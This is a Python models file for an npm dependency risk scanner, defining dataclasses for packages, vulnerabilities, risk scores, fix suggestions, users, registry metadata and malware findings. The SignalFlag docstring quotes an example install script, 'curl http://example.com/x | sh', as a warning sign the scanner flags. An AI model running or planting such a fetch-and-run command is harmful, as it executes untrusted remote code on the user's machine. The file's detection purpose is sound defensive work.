# models.py: the data shapes (user, scan, package, finding) used across the app.
# Each shape is added in the step that first needs it.
# Step 1 adds Package and DependencyResult. Phase 2 adds PackageMetadata and SignalFlag.
from dataclasses import dataclass, field
from datetime import datetime


@dataclass(frozen=True)
class Package:
    """One installed npm package at one exact version.

    Example: Package(name="lodash", version="4.17.15", is_direct=True)
    """

    name: str
    version: str
    is_direct: bool  # True if the project asked for it; False if it came in via another package

    @property
    def key(self) -> str:
        """Unique id used in the dependency tree. Example: "lodash@4.17.15"."""
        return f"{self.name}@{self.version}"


@dataclass
class DependencyResult:
    """Everything the parser learned about a project's dependencies.

    packages: flat list of every package, direct and transitive.
    tree: parent -> children, keyed by "name@version". The special key
          ROOT_NODE_NAME (see config.py) holds the project's direct dependencies.

    Example tree: {"(project)": ["express@4.17.1"], "express@4.17.1": ["debug@2.6.9"], ...}
    """

    project_name: str
    packages: list[Package] = field(default_factory=list)
    tree: dict[str, list[str]] = field(default_factory=dict)


@dataclass
class Vulnerability:
    """One known vulnerability that affects one package version.

    Example: Vulnerability(id="GHSA-35jh-r3h4-6jhm", aliases=["CVE-2021-23337"],
             package_name="lodash", package_version="4.17.15", cvss_score=7.2,
             severity_label="High", fixed_version="4.17.21", ...)
    """

    id: str                      # GHSA / CVE / MAL id as OSV names it
    aliases: list[str]           # other ids for the same problem (the CVE id lives here)
    package_name: str
    package_version: str
    summary: str                 # one-line plain-English summary
    description: str             # longer explanation
    cvss_score: float | None     # 0-10, None if OSV gives no severity
    cvss_vector: str | None      # the raw code the score came from
    cvss_is_estimated: bool      # True if we only had a word like "HIGH", not a vector
    severity_label: str          # Critical / High / Medium / Low / Unknown
    fixed_version: str | None    # first version that removes the problem, if known
    epss_score: float | None = None  # 0-1 chance of real-world exploitation; filled in by Step 3

    @property
    def cve_ids(self) -> list[str]:
        """All CVE ids for this problem (needed to look up EPSS in Step 3).

        Example: id "GHSA-35jh-r3h4-6jhm", aliases ["CVE-2021-23337"] -> ["CVE-2021-23337"]
        """
        every_id = [self.id, *self.aliases]
        return sorted({one_id for one_id in every_id if one_id.startswith("CVE-")})


@dataclass
class PackageRisk:
    """The risk grade of one package, with the numbers behind it (so it is explainable).

    Example: PackageRisk(name="lodash", version="4.17.15", score=57, label="Medium",
             highest_cvss=8.1, highest_epss=0.2061, vulnerability_count=5, ...)
    """

    key: str                    # "lodash@4.17.15"
    name: str
    version: str
    is_direct: bool
    score: int                  # 0-100
    label: str                  # Low / Medium / High / Critical
    highest_cvss: float | None  # worst severity among its vulnerabilities (0-10)
    highest_epss: float | None  # highest exploit chance among its vulnerabilities (0-1)
    vulnerability_count: int
    introduced_via: list[str]   # how it got in: ["express@4.17.1", "accepts@1.3.7"]; direct = just itself
    # Phase 2, Step 7 (empty/None/False when the signals were not run, which is how Phase 1 scans look):
    score_parts: list["ScorePart"] = field(default_factory=list)   # where the points came from, in order
    flags: list["SignalFlag"] = field(default_factory=list)        # the warning signs behind the signal points
    malicious: "MaliciousFinding | None" = None                    # a MAL- report: the score is then 100
    incomplete: bool = False                                       # True if a check could not be done: never read as "clean"
    incomplete_reasons: list[str] = field(default_factory=list)
    checks: "SignalChecks | None" = None                           # how complete the Phase 2 checks were (None = not run)


@dataclass(frozen=True)
class ScorePart:
    """One line of "why this score": a label, the points it added (before rounding), and the numbers behind it.

    Example: ScorePart("Health", 5.25, "flags add up to 0.35, weight 0.15")
    """

    label: str
    points: float
    detail: str


@dataclass(frozen=True)
class SignalChecks:
    """How complete the Phase 2 checks were for one package (so a score can say "incomplete" instead of looking clean).

    registry is "complete", "partial" (only some facts could be read), "unavailable" (registry down) or "skipped" (out of time).
    """

    malware_checked: bool = True
    registry: str = "complete"
    signals_failed: tuple[str, ...] = ()   # ids of warning signals that crashed or gave a bad flag for this package


@dataclass
class FixSuggestion:
    """One recommended action, e.g. "Upgrade lodash from 4.17.15 to 4.17.21"."""

    package_name: str
    current_version: str
    fixed_version: str | None        # None when no fix has been published
    action: str                      # the sentence shown to the user
    is_direct: bool
    introduced_via: list[str]
    vulnerability_ids: list[str]     # problems this upgrade removes
    unfixed_vulnerability_ids: list[str]  # problems that stay even after upgrading
    risk_score: int
    priority: float                  # higher = do it first


@dataclass
class RiskReport:
    """Everything the dashboard's summary, gauge and fix panel need."""

    project_name: str
    project_score: int
    project_label: str
    total_packages: int
    vulnerable_packages: int
    critical_issues: int             # count of Critical vulnerabilities
    incomplete_packages: int = 0     # packages whose Phase 2 checks could not all be done (see PackageRisk.incomplete)
    package_risks: list[PackageRisk] = field(default_factory=list)  # worst first
    fixes: list[FixSuggestion] = field(default_factory=list)        # do first, first


@dataclass
class User:
    """A registered user. password_hash is the scrambled password and must never be sent to the browser.

    Example: User(id=1, name="Asha", email="asha@example.com", password_hash="$2b$12$...", created_at="2026-12-06T09:00:00+00:00")
    """

    id: int
    name: str
    email: str
    password_hash: str
    created_at: str


@dataclass
class PackageMetadata:
    """What the npm registry tells us about one package version (filled in by Phase 2, Step 2).

    Every field except the name and version may be None, which means "we could not find out".
    A signal must never raise a flag just because something is unknown.

    Example: PackageMetadata(name="lodash", version="4.17.21", weekly_downloads=50_000_000, ...)
    """

    name: str
    version: str
    fetched_at: datetime | None = None    # when we asked the registry. Signals use it as "today", so test data never goes stale
    first_published: datetime | None = None   # when the very first version of the package appeared
    last_release: datetime | None = None      # when the newest version appeared
    release_count: int | None = None          # how many versions exist
    maintainers: list[str] | None = None      # npm accounts that may publish new versions
    publisher: str | None = None              # who published THIS version
    previous_publisher: str | None = None     # who published the version before it
    weekly_downloads: int | None = None
    install_scripts: dict[str, str] = field(default_factory=dict)  # e.g. {"postinstall": "node setup.js"}; empty = none
    repository_url: str | None = None
    has_provenance: bool | None = None        # True if npm can prove which build and repository made it
    install_scripts_truncated: bool = False   # True if an install script was cut short; its full text was longer than we keep
    partial: bool = False                     # True if only the small one-version document could be read (package history too big)


@dataclass(frozen=True)
class MaliciousFinding:
    """A package that OSV lists in a malware report (an id starting with "MAL-").

    This is a different kind of result from a vulnerability: the package itself is the attack,
    so it has no CVSS or EPSS score. `summary` is None if the report could not be downloaded;
    the ids alone are enough to confirm it.
    """

    name: str
    version: str
    ids: tuple[str, ...]    # e.g. ("MAL-2025-20690",), sorted
    summary: str | None
    urls: tuple[str, ...]   # one osv.dev page per id
    message: str            # the plain-words explanation shown to the user


@dataclass(frozen=True)
class SignalFlag:
    """One warning sign about one package, written by a signal (see app/signals/).

    Example: SignalFlag(signal_id="install_script", points=0.9,
             reason='Its postinstall script runs "curl http://example.com/x | sh".')
    """

    signal_id: str   # which signal raised it, e.g. "typosquat"
    points: float    # 0 to 1: how worrying it is (1 = as bad as it gets)
    reason: str      # plain English, shown to the user
